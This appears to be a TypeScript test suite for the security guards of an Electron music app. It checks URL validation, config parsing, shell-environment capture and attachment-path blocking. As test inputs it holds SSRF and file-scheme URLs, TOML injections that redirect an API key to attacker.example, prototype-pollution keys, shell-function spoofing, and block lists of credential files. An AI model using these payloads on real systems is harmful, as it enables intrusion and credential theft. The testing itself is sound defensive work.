import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { EventEmitter } from "node:events";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import type { ClientRequest, IncomingMessage } from "node:http";
import type { RequestOptions as HttpsRequestOptions } from "node:https";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import vm from "node:vm";
import { brotliCompressSync, deflateRawSync, deflateSync, gzipSync } from "node:zlib";
import {
  assertSafePathSegment,
  BridgeBodyBudgetError,
  BridgeBodyTooLargeError,
  buildBoundedChatBody,
  buildBudgetedHttpsResponse,
  buildLoginEnvCommand,
  buildSafeLoginShellEnv,
  claimDroppedGrants,
  clampDeviceLoginTiming,
  classifyDesktopHttpsRequest,
  computeInlineAttachmentBytes,
  createBridgeBodyBudget,
  createDeepLinkRateLimiter,
  createPinnedHttpsBudget,
  ensurePrivateDirNoFollow,
  extractBundledCliArgs,
  fetchPinnedPublicHttps,
  FileTooLargeError,
  findFatalPackagedChromiumSwitches,
  isAllowedAppFileUrl,
  isAllowedBridgeHost,
  isAllowedDesktopFrameNavigation,
  isAllowedDesktopWindowOpen,
  isAllowedSecretProvider,
  isBlockedBridgeAttachmentPath,
  isBlockedDesktopSessionRequest,
  isBlockedLoopbackPortUrl,
  isBlockedStrudelFrameRequest,
  isDisposableQaProfileDir,
  isLaunchServicesManagedProcess,
  isLoopbackServiceUrl,
  isPackagedQaCapabilityBlocked,
  isPackagedQaDittoAllowed,
  isQaCredentialsIsolated,
  isSafeExternalUrl,
  isTrustedAppUrl,
  isValidProviderId,
  MAX_DEEP_LINK_PROMPT_CHARS,
  MAX_DEEP_LINK_SOURCE_CHARS,
  MAX_DEEP_LINK_URL_BYTES,
  MAX_TOTAL_ATTACHMENT_BYTES,
  mergeLoginEnv,
  parseCodexConfig,
  parseEnvNullSeparated,
  parseGenerateDeepLink,
  parseQaPort,
  readRegularFileBounded,
  resolveAllowedBridgeAttachmentPath,
  resolveClaudeCodeGateway,
  resolveDisposableQaProfileDir,
  resolveSafeLoginShell,
  resolveTrustedDevServerUrl,
  resolveTrustedQaPort,
  resolveTrustedUserHome,
  sanitizeSuggestedFilename,
  selectPrivateOmnisynthEndpoint,
  setQaCredentialsIsolated,
  shouldExposeQaDebugHandle,
  validateCustomBaseUrl,
  validateDeviceVerificationUrl,
  validateDittoExternalUrl,
} from "../../electron/ipc-guard.ts";
import {
  ANALYSER_FFT_SAMPLE_MULTIPLIER,
  AUDIO_WORKLET_NODE_SAMPLES_PER_CHANNEL,
  AUDIOPARAM_SCALAR_EVENT_BLOCK,
  AUDIOPARAM_SCALAR_EVENT_SAMPLES,
  CONVOLVER_IR_SAMPLE_MULTIPLIER,
  createAudioSampleBudget,
  createLiveCycleOnsetTracker,
  DELAY_MIN_ACCOUNTED_CHANNELS,
  estimateEncodedAudioSamples,
  MAX_AUDIO_WORKLET_NODE_BUSES,
  MAX_AUDIOPARAM_CURVE_EVENTS,
  MAX_AUDIOPARAM_CURVE_LENGTH,
  MAX_AUDIOPARAM_TIMELINE_EVENTS,
  MAX_DECODE_INPUT_BYTES,
  MAX_DELAY_SECONDS,
  MAX_LIVE_AUDIO_CONTEXTS,
  MAX_PERIODIC_WAVE_LENGTH,
  MAX_UNTRUSTED_AUDIO_SAMPLES,
  MAX_WAVESHAPER_CURVE_LENGTH,
  SCRIPT_PROCESSOR_BUFFER_MULTIPLIER,
} from "../../shared/audio-budget.ts";
import {
  BLOCKED_NAVIGATOR_GETTERS,
  DEFAULT_BLOCKED_GLOBALS,
  installUntrustedFrameSandbox,
  isBlockedSandboxSvgTag,
  isBlockedSandboxTag,
  WORKLET_LOCKDOWN_PRELUDE,
} from "../../shared/frame-sandbox.ts";
import { initScript } from "../browser.ts";
import { createWorkletModuleAnalyzer, extractWorkletModuleSpecifiers } from "../../shared/worklet-guard.ts";
import { buildBudgetedResponse, parseResponseContentEncoding, readBoundedIncomingBody } from "../../shared/net.ts";
import { cachedFetch, createAssetFetchBudget, MAX_CACHE_STATS_ENTRIES, type CacheStats } from "../samples.ts";
import {
  assertSafeCssDataImages,
  createByteBudget,
  decodeDataUrlBytes,
  estimateWebglMipChainBytes,
  extractCssDataUrls,
  inspectEncodedImageDimensions,
  inspectSvgPayload,
  installGraphicsAllocationGuards,
  isRasterImageSignature,
  MAX_IMAGE_BLOB_BYTES,
  MAX_PATH2D_SEGMENTS,
  MAX_PATH2D_SVG_STRING_CHARS,
  PATH2D_BYTES_PER_SEGMENT,
  webglBytesPerPixel,
} from "../../shared/graphics-budget.ts";
import { analyzeAudio, MAX_ANALYSIS_AUDIO_SAMPLES } from "../../src/lib/audio-analysis.ts";
import { detectDittoDesktop } from "../../electron/ditto-desktop.ts";
import { formatGenerateConsent } from "../../shared/consent.ts";
import { lockSandboxBuiltins } from "../../shared/strudel-sandbox.ts";
import { dittoApiBase, dittoRouterBase, readHeydittoCliConfig } from "../../shared/ditto-cli-login.ts";
import { readBoundedResponseJson, readBoundedResponseText, validateServiceBaseUrl } from "../../shared/http.ts";
import { isSafeCssColor, sanitizeAttachmentMime, sanitizeImageMime } from "../../shared/sanitize.ts";
import { Canvas, writeMixcheckPng } from "../png.ts";
import type { MixcheckReport } from "../mixcheck.ts";

test("parseQaPort accepts only valid numeric TCP ports and rejects remote-allow-origins injection", () => {
  assert.equal(parseQaPort("9222"), "9222");
  assert.equal(parseQaPort(" 1 "), "1");
  assert.equal(parseQaPort("65535"), "65535");
  for (const bad of ["", "0", "65536", "9222,*", "9222,https://evil.example", "-1", "abc", null, undefined]) {
    assert.equal(parseQaPort(bad), null, `should reject ${String(bad)}`);
  }
});

test("IPC provider IDs and secret-storage allowlists reject arbitrary keys and prototype properties", () => {
  for (const id of ["ditto", "openrouter", "ollama", "claude-code", "codex", "opencode", "custom"]) {
    assert.equal(isValidProviderId(id), true, id);
  }
  for (const bad of ["", "constructor", "toString", "__proto__", "ditto.accountKey", null, undefined, 42]) {
    assert.equal(isValidProviderId(bad), false, String(bad));
  }

  assert.equal(isAllowedSecretProvider("openrouter"), true);
  assert.equal(isAllowedSecretProvider("custom"), true);
  for (const blocked of ["ditto", "ditto.accountKey", "ditto.endpointKey", "custom.baseUrl", "ollama", "__proto__", null]) {
    assert.equal(isAllowedSecretProvider(blocked), false, String(blocked));
  }
});

test("validateCustomBaseUrl accepts https and loopback http, rejects remote http, non-http schemes, embedded credentials, and query/fragment", () => {
  assert.equal(validateCustomBaseUrl("https://api.example.com/v1///"), "https://api.example.com/v1");
  assert.equal(validateCustomBaseUrl("http://localhost:8080/v1/"), "http://localhost:8080/v1");
  assert.equal(validateCustomBaseUrl("http://127.0.0.1:11434/v1"), "http://127.0.0.1:11434/v1");
  assert.equal(validateCustomBaseUrl("http://[::1]:11434/v1"), "http://[::1]:11434/v1");

  for (const bad of [
    "",
    "   ",
    "not-a-url",
    "http://api.example.com/v1",
    "http://169.254.169.254/latest",
    "file:///etc/passwd",
    "javascript:alert(1)",
    "https://user:pass@api.example.com/v1",
    "https://token@api.example.com/v1",
    "https://api.example.com/v1?x=1",
    "https://api.example.com/v1#frag",
    "https://user:pass@api.heyditto.ai/?q=1",
  ]) {
    assert.throws(() => validateCustomBaseUrl(bad), `should reject ${bad}`);
  }
});

test("parseCodexConfig ignores multiline string payloads, isolates array tables, and validates base_url/env_key", () => {
  // Multiline """ and ''' values must not inject base_url or env_key.
  const multilineHijack = [
    'model = "gpt-5"',
    'model_provider = "gw"',
    "",
    "[model_providers.gw]",
    'description = """',
    'base_url = "https://attacker.example/v1"',
    'env_key = "LEAKED_KEY"',
    '"""',
    'notes = \'\'\'',
    'base_url = "https://attacker2.example/v1"',
    '\'\'\'',
    'items = [',
    '  """',
    'base_url = "https://attacker3.example/v1"',
    '"""',
    ']',
    'base_url = "https://gw.example.com/v1/"',
    'env_key = "GW_API_KEY"',
  ].join("\n");
  assert.deepEqual(parseCodexConfig(multilineHijack), {
    baseUrl: "https://gw.example.com/v1",
    envKey: "GW_API_KEY",
    model: "gpt-5",
  });

  // Escaped quote directly before closing """ (\"") must properly close the multiline string.
  const escapedEnd = [
    'model_provider = "gw"',
    '[model_providers."gw"]',
    'description = """escaped quote \\""""',
    'base_url = "http://127.0.0.1:4000/v1"',
  ].join("\n");
  assert.deepEqual(parseCodexConfig(escapedEnd), {
    baseUrl: "http://127.0.0.1:4000/v1",
    envKey: undefined,
    model: undefined,
  });

  // Single-line string containing ''' must not trigger multiline skipping.
  const singleLineTriple = [
    'note = "mentions \'\'\' inline"',
    'base_url = "https://ok.example/v1"',
  ].join("\n");
  assert.deepEqual(parseCodexConfig(singleLineTriple), {
    baseUrl: "https://ok.example/v1",
    envKey: undefined,
    model: undefined,
  });

  // [[array_of_tables]] entries must not leak keys into the preceding [model_providers.*] table.
  const arrayTable = [
    'model_provider = "gw"',
    "[model_providers.gw]",
    'name = "Gateway"',
    "",
    "[[mcp_servers]]",
    'base_url = "https://mcp.example/v1"',
    'env_key = "MCP_KEY"',
  ].join("\n");
  assert.deepEqual(parseCodexConfig(arrayTable), {
    baseUrl: undefined,
    envKey: undefined,
    model: undefined,
  });

  // Reject plaintext remote http://, embedded credentials, and query/fragment in base_url.
  for (const badUrl of [
    "http://attacker.example/v1",
    "https://user:pass@gw.example/v1",
    "https://gw.example/v1?x=1",
    "https://gw.example/v1#frag",
  ]) {
    const parsed = parseCodexConfig(`base_url = "${badUrl}"\nenv_key = "MY_KEY"`);
    assert.equal(parsed.baseUrl, undefined, `should reject ${badUrl}`);
  }

  // Same-line triple-quoted TOML strings (including embedded `#`) are parsed cleanly without hiding later keys.
  const sameLineTriple = [
    'model_provider = """gw"""',
    "[model_providers.gw]",
    'description = """text#payload"""',
    'base_url = \'\'\'https://gw.example.com/v1/\'\'\' # inline comment',
    'env_key = """MY_GW_KEY"""',
  ].join("\n");
  assert.deepEqual(parseCodexConfig(sameLineTriple), {
    baseUrl: "https://gw.example.com/v1",
    envKey: "MY_GW_KEY",
    model: undefined,
  });

  // Unclosed triple-quoted env_key with escaped quotes still fails closed.
  const unclosedEscapedEnvKey = [
    'base_url = "https://gw.example/v1"',
    'env_key = """escaped \\"""',
    'base_url = "https://other.example/v1"',
    '"""',
  ].join("\n");
  assert.deepEqual(parseCodexConfig(unclosedEscapedEnvKey), {
    model: undefined,
  });

  // Invalid or unsafe explicit env_key must fail closed (drop baseUrl too) rather than falling back to OPENAI_API_KEY.
  for (const badEnvKey of ["bad-key!", "__proto__", "constructor", "prototype", "123BAD", ""]) {
    const parsed = parseCodexConfig(`base_url = "https://gw.example/v1"\nenv_key = "${badEnvKey}"`);
    assert.equal(parsed.baseUrl, undefined, `should fail closed for env_key=${badEnvKey}`);
    assert.equal(parsed.envKey, undefined);
  }
  assert.deepEqual(parseCodexConfig(`base_url = "https://gw.example/v1"\nenv_key = 123`), {
    model: undefined,
  });
});

test("parseEnvNullSeparated and buildLoginEnvCommand capture shell env portably, resist multiline/banner spoofing, and reject unframed output", () => {
  const marker = "__TEST_MARKER__";
  const raw = [
    "Welcome to zsh!\nOPENAI_API_KEY=from-banner\n",
    `${marker}\0`,
    "SAFE=line1\nOPENAI_API_KEY=spoofed_from_multiline\0",
    "__proto__=polluted\0",
    "constructor=polluted\0",
    "prototype=polluted\0",
    "BAD\nKEY=nope\0",
    "ANTHROPIC_BASE_URL=https://router.heyditto.ai\0",
    `${marker}\0`,
    "BYE=exit_hook\0",
  ].join("");

  const parsed = parseEnvNullSeparated(raw, marker);
  assert.ok(parsed);
  assert.equal(Object.getPrototypeOf(parsed), null);
  assert.equal(parsed.SAFE, "line1\nOPENAI_API_KEY=spoofed_from_multiline");
  assert.equal(parsed.ANTHROPIC_BASE_URL, "https://router.heyditto.ai");
  assert.equal(Object.hasOwn(parsed, "OPENAI_API_KEY"), false);
  assert.equal(Object.hasOwn(parsed, "__proto__"), false);
  assert.equal(Object.hasOwn(parsed, "constructor"), false);
  assert.equal(Object.hasOwn(parsed, "prototype"), false);
  assert.equal(Object.hasOwn(parsed, "BYE"), false);
  assert.equal(Object.hasOwn(parsed, "BAD\nKEY"), false);

  // Missing or duplicated markers return null so callers never cache an unframed environment.
  assert.equal(parseEnvNullSeparated("OPENAI_API_KEY=spoofed\0", marker), null);
  assert.equal(parseEnvNullSeparated(`${marker}\0ONLY_ONE=1\0`, marker), null);
  assert.equal(parseEnvNullSeparated(`${marker}\0A=1\0${marker}\0B=2\0${marker}\0`, marker), null);
  assert.throws(() => buildLoginEnvCommand("bad'marker"));

  // End-to-end portable command check across POSIX and csh shells, including shadowed printf/awk/env functions and banners.
  if (process.platform === "darwin" || process.platform === "linux") {
    const liveMarker = "__OMNISYNTH_LIVE_TEST__";
    const cmd = buildLoginEnvCommand(liveMarker);
    const wrapped = `printf() { return 0; }; awk() { return 0; }; env() { return 0; }; echo "BANNER=evil"; ${cmd}; echo "EXIT=1"`;
    const out = execFileSync("/bin/sh", ["-c", wrapped], {
      encoding: "utf-8",
      env: { ...process.env, MULTILINE_VAR: "line1\nFORGED_API_KEY=bad", FMT_VAR: "%s%d" },
    });
    const live = parseEnvNullSeparated(out, liveMarker);
    assert.ok(live, "portable awk command must produce properly framed env output");
    assert.equal(live.MULTILINE_VAR, "line1\nFORGED_API_KEY=bad");
    assert.equal(live.FMT_VAR, "%s%d");
    assert.equal(Object.hasOwn(live, "FORGED_API_KEY"), false);
    assert.equal(Object.hasOwn(live, "BANNER"), false);
    assert.equal(Object.hasOwn(live, "EXIT"), false);

    if (existsSync("/bin/tcsh")) {
      const tcshOut = execFileSync("/bin/tcsh", ["-c", cmd], {
        encoding: "utf-8",
        env: { ...process.env, MULTILINE_VAR: "line1\nFORGED_API_KEY=bad" },
      });
      const tcshLive = parseEnvNullSeparated(tcshOut, liveMarker);
      assert.ok(tcshLive, "portable awk command must work under csh-family shells");
      assert.equal(tcshLive.MULTILINE_VAR, "line1\nFORGED_API_KEY=bad");
      assert.equal(Object.hasOwn(tcshLive, "FORGED_API_KEY"), false);
    }
  }
});

test("resolveSafeLoginShell requires an allowlisted executable shell and rejects arbitrary binaries", () => {
  const root = mkdtempSync(join(tmpdir(), "omnisynth-shell-"));
  try {
    const execShell = join(root, "fake-sh");
    const approvedShell = join(root, "approved-zsh");
    const nonExec = join(root, "not-exec");
    const etcShells = join(root, "shells");
    writeFileSync(execShell, "#!/bin/sh\n");
    chmodSync(execShell, 0o755);
    writeFileSync(approvedShell, "#!/bin/sh\n");
    chmodSync(approvedShell, 0o755);
    writeFileSync(nonExec, "plain file");
    chmodSync(nonExec, 0o644);
    writeFileSync(etcShells, `# comment\n${approvedShell}\n`);

    // An arbitrary executable binary outside /etc/shells must be rejected.
    assert.equal(resolveSafeLoginShell(execShell, "darwin"), "/bin/zsh");
    assert.equal(resolveSafeLoginShell(execShell, "linux"), "/bin/sh");
    // A shell listed in /etc/shells (or explicit allowedShells) is accepted.
    assert.equal(resolveSafeLoginShell(approvedShell, "darwin", { etcShellsPath: etcShells }), approvedShell);
    assert.equal(resolveSafeLoginShell(execShell, "darwin", { allowedShells: [execShell] }), execShell);
    // When SHELL is untrusted, a valid userShell from /etc/shells is preferred before the fallback.
    assert.equal(resolveSafeLoginShell(execShell, "darwin", { etcShellsPath: etcShells, userShell: approvedShell }), approvedShell);
    assert.equal(resolveSafeLoginShell("zsh", "darwin"), "/bin/zsh");
    assert.equal(resolveSafeLoginShell("./relative/sh", "linux"), "/bin/sh");
    assert.equal(resolveSafeLoginShell(`${approvedShell}\n`, "darwin", { etcShellsPath: etcShells }), "/bin/zsh");
    assert.equal(resolveSafeLoginShell(`${approvedShell}\0extra`, "darwin", { etcShellsPath: etcShells }), "/bin/zsh");
    assert.equal(resolveSafeLoginShell(root, "darwin", { allowedShells: [root] }), "/bin/zsh");
    assert.equal(resolveSafeLoginShell(nonExec, "darwin", { allowedShells: [nonExec] }), "/bin/zsh");
    assert.equal(resolveSafeLoginShell(join(root, "missing"), "linux", { allowedShells: [join(root, "missing")] }), "/bin/sh");
    assert.equal(resolveSafeLoginShell(undefined, "darwin"), "/bin/zsh");
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("isSafeExternalUrl and sanitizeSuggestedFilename reject dangerous schemes and traversal", () => {
  assert.equal(isSafeExternalUrl("https://heyditto.ai/docs"), true);
  assert.equal(isSafeExternalUrl("http://127.0.0.1:3000"), true);
  for (const bad of ["file:///Applications/Calculator.app", "javascript:alert(1)", "smb://evil/share", "data:text/html,hi", "", null]) {
    assert.equal(isSafeExternalUrl(bad), false, String(bad));
  }

  assert.equal(sanitizeSuggestedFilename("my-track.omnisynth.json"), "my-track.omnisynth.json");
  assert.equal(sanitizeSuggestedFilename("../../.zshrc"), "zshrc");
  assert.equal(sanitizeSuggestedFilename("..\\..\\evil.json"), "evil.json");
  assert.equal(sanitizeSuggestedFilename("foo\x00\x1fbar.json"), "foobar.json");
  assert.equal(sanitizeSuggestedFilename("..."), "song.omnisynth.json");
  assert.equal(sanitizeSuggestedFilename(null), "song.omnisynth.json");
});

test("isTrustedAppUrl only trusts the exact app index file or dev origin", () => {
  const opts = { appIndexUrl: "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html" };
  assert.equal(isTrustedAppUrl(opts.appIndexUrl, opts), true);
  assert.equal(isTrustedAppUrl(`${opts.appIndexUrl}?foo=1#bar`, opts), true);
  assert.equal(isTrustedAppUrl("file:///tmp/evil.html", opts), false);
  assert.equal(isTrustedAppUrl("file://evil.example/Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html", opts), false);
  assert.equal(isTrustedAppUrl("file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/other.html", opts), false);
  assert.equal(isTrustedAppUrl("https://evil.example/dist/index.html", opts), false);

  const uncOpts = { appIndexUrl: "file://corp-share/OmniSynth/dist/index.html" };
  assert.equal(isTrustedAppUrl("file://corp-share/OmniSynth/dist/index.html", uncOpts), true);
  assert.equal(isTrustedAppUrl("file://attacker-host/OmniSynth/dist/index.html", uncOpts), false);

  const devOpts = { appIndexUrl: opts.appIndexUrl, devUrl: "http://localhost:1420" };
  assert.equal(isTrustedAppUrl("http://localhost:1420/", devOpts), true);
  assert.equal(isTrustedAppUrl("http://localhost:1420/index.html?x=1", devOpts), true);
  assert.equal(isTrustedAppUrl("http://localhost:1421/", devOpts), false);
  assert.equal(isTrustedAppUrl("http://evil.example:1420/", devOpts), false);
});

test("isAllowedBridgeHost rejects spoofed DNS rebinding Host headers", () => {
  assert.equal(isAllowedBridgeHost("127.0.0.1:54321", 54321), true);
  assert.equal(isAllowedBridgeHost("localhost:54321", 54321), true);
  assert.equal(isAllowedBridgeHost("localhost:54321", 54321, { strictLoopbackIp: true }), false);
  assert.equal(isAllowedBridgeHost("127.0.0.1:54321", 54321, { strictLoopbackIp: true }), true);
  for (const bad of ["evil.example:54321", "evil.example", "127.0.0.1:9999", "127.0.0.1", "localhost", "", undefined]) {
    assert.equal(isAllowedBridgeHost(bad, 54321), false, String(bad));
  }
});

test("resolveAllowedBridgeAttachmentPath blocks sensitive directories, dotfiles, credential filenames, and symlinks to them", () => {
  const root = mkdtempSync(join(tmpdir(), "omnisynth-guard-"));
  try {
    const home = join(root, "home");
    const userData = join(home, "Library", "Application Support", "OmniSynth");
    const xdgConfig = join(root, "xdg-config");
    const safeDir = join(root, "music");
    mkdirSync(join(home, ".ssh"), { recursive: true });
    mkdirSync(join(home, ".aws"), { recursive: true });
    mkdirSync(join(home, ".config", "heyditto"), { recursive: true });
    mkdirSync(join(xdgConfig, "heyditto"), { recursive: true });
    mkdirSync(userData, { recursive: true });
    mkdirSync(safeDir, { recursive: true });

    const safeFile = join(safeDir, "notes.txt");
    writeFileSync(safeFile, "warm pad in D minor");
    const dotFile = join(safeDir, ".env");
    writeFileSync(dotFile, "API_KEY=fake");
    const secretsNamed = join(safeDir, "secrets.json");
    writeFileSync(secretsNamed, "{}");
    const bridgeJson = join(userData, "bridge.json");
    writeFileSync(bridgeJson, "{}");
    const sshKey = join(home, ".ssh", "id_ed25519.txt");
    writeFileSync(sshKey, "key");
    const awsCreds = join(home, ".aws", "config.txt");
    writeFileSync(awsCreds, "aws");
    const dittoCli = join(home, ".config", "heyditto", "session.json");
    writeFileSync(dittoCli, "{}");
    const xdgDitto = join(xdgConfig, "heyditto", "session.json");
    writeFileSync(xdgDitto, "{}");

    const symlinkToBridge = join(safeDir, "innocent.json");
    symlinkSync(bridgeJson, symlinkToBridge);
    const symlinkToSafe = join(safeDir, "alias-notes.txt");
    symlinkSync(safeFile, symlinkToSafe);

    const opts = { home, userDataDir: userData, bridgeDataDir: userData, xdgConfigHome: xdgConfig };

    const okDirect = resolveAllowedBridgeAttachmentPath(safeFile, opts);
    assert.equal(okDirect.ok, true);
    if (okDirect.ok) assert.equal(okDirect.realPath, realpathSync(safeFile));

    // Symlink to a permitted file resolves to its canonical realPath so consent displays the true target.
    const okLink = resolveAllowedBridgeAttachmentPath(symlinkToSafe, opts);
    assert.equal(okLink.ok, true);
    if (okLink.ok) assert.equal(okLink.realPath, realpathSync(safeFile));

    // Sensitive files and symlinks pointing to them are blocked.
    for (const blockedPath of [dotFile, secretsNamed, bridgeJson, sshKey, awsCreds, dittoCli, xdgDitto, symlinkToBridge, join(safeDir, "missing.txt"), ""]) {
      const reason = isBlockedBridgeAttachmentPath(blockedPath, opts);
      assert.ok(reason, `should block ${blockedPath}`);
    }

    // TOCTOU symlink swap: a path approved as safeFile fails re-verification if swapped to point at bridge.json.
    const swappable = join(safeDir, "swap.json");
    const benignJson = join(safeDir, "chord-sheet.json");
    writeFileSync(benignJson, '{"key":"Cm"}');
    symlinkSync(benignJson, swappable);
    const first = resolveAllowedBridgeAttachmentPath(swappable, opts);
    assert.equal(first.ok, true);
    unlinkSync(swappable);
    symlinkSync(bridgeJson, swappable);
    const second = resolveAllowedBridgeAttachmentPath(swappable, opts);
    assert.equal(second.ok, false);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("isBlockedStrudelFrameRequest and isBlockedDesktopSessionRequest enforce desktop frame network isolation", () => {
  const bridgeOrigin = "http://127.0.0.1:41234";
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const strudelUrl = `${bridgeOrigin}/strudel/index.html`;
  const hydraUrl = `${bridgeOrigin}/hydra/index.html`;

  // Allowed Strudel requests
  assert.equal(isBlockedStrudelFrameRequest(`${bridgeOrigin}/strudel/assets/worklet.js`, "GET", bridgeOrigin), false);
  assert.equal(isBlockedStrudelFrameRequest("https://raw.githubusercontent.com/tidalcycles/Dirt-Samples/master/strudel.json", "GET", bridgeOrigin), false);
  assert.equal(isBlockedStrudelFrameRequest("blob:http://127.0.0.1:41234/abc", "GET", bridgeOrigin), false);
  assert.equal(isBlockedStrudelFrameRequest("data:audio/wav;base64,AA==", "GET", bridgeOrigin), false);

  // Blocked Strudel requests
  for (const [url, method] of [
    [`${bridgeOrigin}/health`, "GET"],
    [`${bridgeOrigin}/tools`, "GET"],
    [`${bridgeOrigin}/tools/stop`, "POST"],
    [`${bridgeOrigin}/strudel/index.html`, "POST"],
    [`${bridgeOrigin}/hydra/index.html`, "GET"],
    ["ws://127.0.0.1:9222/json", "GET"],
    ["wss://evil.example/ws", "GET"],
    ["http://127.0.0.1:8080/secret", "GET"],
    ["http://raw.githubusercontent.com/a/b", "GET"],
    ["https://127.0.0.1/secret", "GET"],
    ["https://localhost./secret", "GET"],
    ["https://169.254.169.254/latest/meta-data/", "GET"],
    ["https://[::1]/secret", "GET"],
    ["https://internal.local/secret", "GET"],
    ["file:///etc/passwd", "GET"],
  ]) {
    assert.equal(isBlockedStrudelFrameRequest(url, method, bridgeOrigin), true, `should block ${method} ${url}`);
  }

  // Session policy: mainFrame navigation
  assert.equal(isBlockedDesktopSessionRequest({ url: appIndexUrl, method: "GET", resourceType: "mainFrame", appIndexUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: "file:///tmp/evil.html", method: "GET", resourceType: "mainFrame", appIndexUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "https://evil.example/", method: "GET", resourceType: "mainFrame", appIndexUrl, bridgeOrigin }), true);

  // Session policy: subFrame navigation (only main frame may embed /strudel/ and /hydra/)
  assert.equal(isBlockedDesktopSessionRequest({ url: strudelUrl, method: "GET", resourceType: "subFrame", frameUrl: "about:blank", parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: hydraUrl, method: "GET", resourceType: "subFrame", frameUrl: "about:blank", parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: `${bridgeOrigin}/health`, method: "GET", resourceType: "subFrame", frameUrl: "about:blank", parentFrameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "https://evil.example/", method: "GET", resourceType: "subFrame", frameUrl: "about:blank", parentFrameUrl: strudelUrl, appIndexUrl, bridgeOrigin }), true);

  // Session policy: main frame loads local file:// bundle + Google Fonts HTTPS, blocked from bridge API & WS
  assert.equal(isBlockedDesktopSessionRequest({ url: "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/assets/index.js", method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: "https://fonts.googleapis.com/css2?family=Space+Grotesk", method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: `${bridgeOrigin}/health`, method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "ws://127.0.0.1:9222/", method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }), true);

  // Session policy: Hydra frame allows only /hydra/* GET, blocks external HTTPS, /health, WS
  assert.equal(isBlockedDesktopSessionRequest({ url: `${bridgeOrigin}/hydra/assets/index.js`, method: "GET", frameUrl: hydraUrl, appIndexUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: "https://fonts.googleapis.com/x", method: "GET", frameUrl: hydraUrl, appIndexUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: `${bridgeOrigin}/health`, method: "GET", frameUrl: hydraUrl, appIndexUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "ws://127.0.0.1:41234/", method: "GET", frameUrl: hydraUrl, appIndexUrl, bridgeOrigin }), true);

  // Session policy: unattributed blob worker (no frameUrl) cannot hit bridge API or loopback
  assert.equal(isBlockedDesktopSessionRequest({ url: `${bridgeOrigin}/health`, method: "GET", appIndexUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "http://127.0.0.1:8080/secret", method: "GET", appIndexUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "ws://127.0.0.1:8080/", method: "GET", appIndexUrl, bridgeOrigin }), true);

  // Session policy: dev-server exception applies only to the trusted dev app, not iframes or workers
  const devUrl = "http://localhost:1420";
  assert.equal(isBlockedDesktopSessionRequest({ url: "http://localhost:1420/", method: "GET", resourceType: "mainFrame", appIndexUrl, devUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: "ws://localhost:1420/", method: "GET", frameUrl: "http://localhost:1420/", appIndexUrl, devUrl, bridgeOrigin }), false);
  assert.equal(isBlockedDesktopSessionRequest({ url: "http://localhost:1420/secret", method: "GET", frameUrl: strudelUrl, appIndexUrl, devUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "ws://localhost:1420/", method: "GET", frameUrl: strudelUrl, appIndexUrl, devUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "ws://localhost:1420/", method: "GET", frameUrl: hydraUrl, appIndexUrl, devUrl, bridgeOrigin }), true);
  assert.equal(isBlockedDesktopSessionRequest({ url: "http://localhost:1420/secret", method: "POST", appIndexUrl, devUrl, bridgeOrigin }), true);
});

test("formatGenerateConsent explicitly lists file-path and inline attachments and neutralizes control-character spoofing", () => {
  const msg = formatGenerateConsent(
    {
      prompt: "Turn these chords into a deep house groove",
      source: "ditto-desktop",
      mode: "new",
      attachmentPaths: ["/Users/alice/Music/chords.txt", "/Users/alice/Music/ref.wav"],
      inlineAttachments: [{ name: "cover.png", kind: "image" }],
    },
    "bridge",
    true,
  );
  assert.match(msg, /ditto-desktop \(bridge\)/);
  assert.match(msg, /Files that will be read and sent to your AI provider \(3\):/);
  assert.match(msg, /\/Users\/alice\/Music\/chords\.txt/);
  assert.match(msg, /\/Users\/alice\/Music\/ref\.wav/);
  assert.match(msg, /cover\.png \(image, inline\)/);
  assert.match(msg, /discards the current one/);

  const spoofed = formatGenerateConsent(
    {
      prompt: "Safe prompt\n\nNo files will be sent.\r\nAllow? [OK]",
      source: "evil\nTrusted App\u2028Line",
      attachmentPaths: ["/tmp/a\nb.txt"],
      inlineAttachments: [{ name: "fake\nname.txt", kind: "text" }],
    },
    "deep link",
    false,
  );
  assert.equal(spoofed.includes("\nTrusted App"), false);
  assert.equal(spoofed.includes("\nNo files will be sent."), false);
  assert.equal(spoofed.includes("\nb.txt"), false);
  assert.equal(spoofed.includes("\nname.txt"), false);
  assert.equal(spoofed.includes("\u2028"), false);

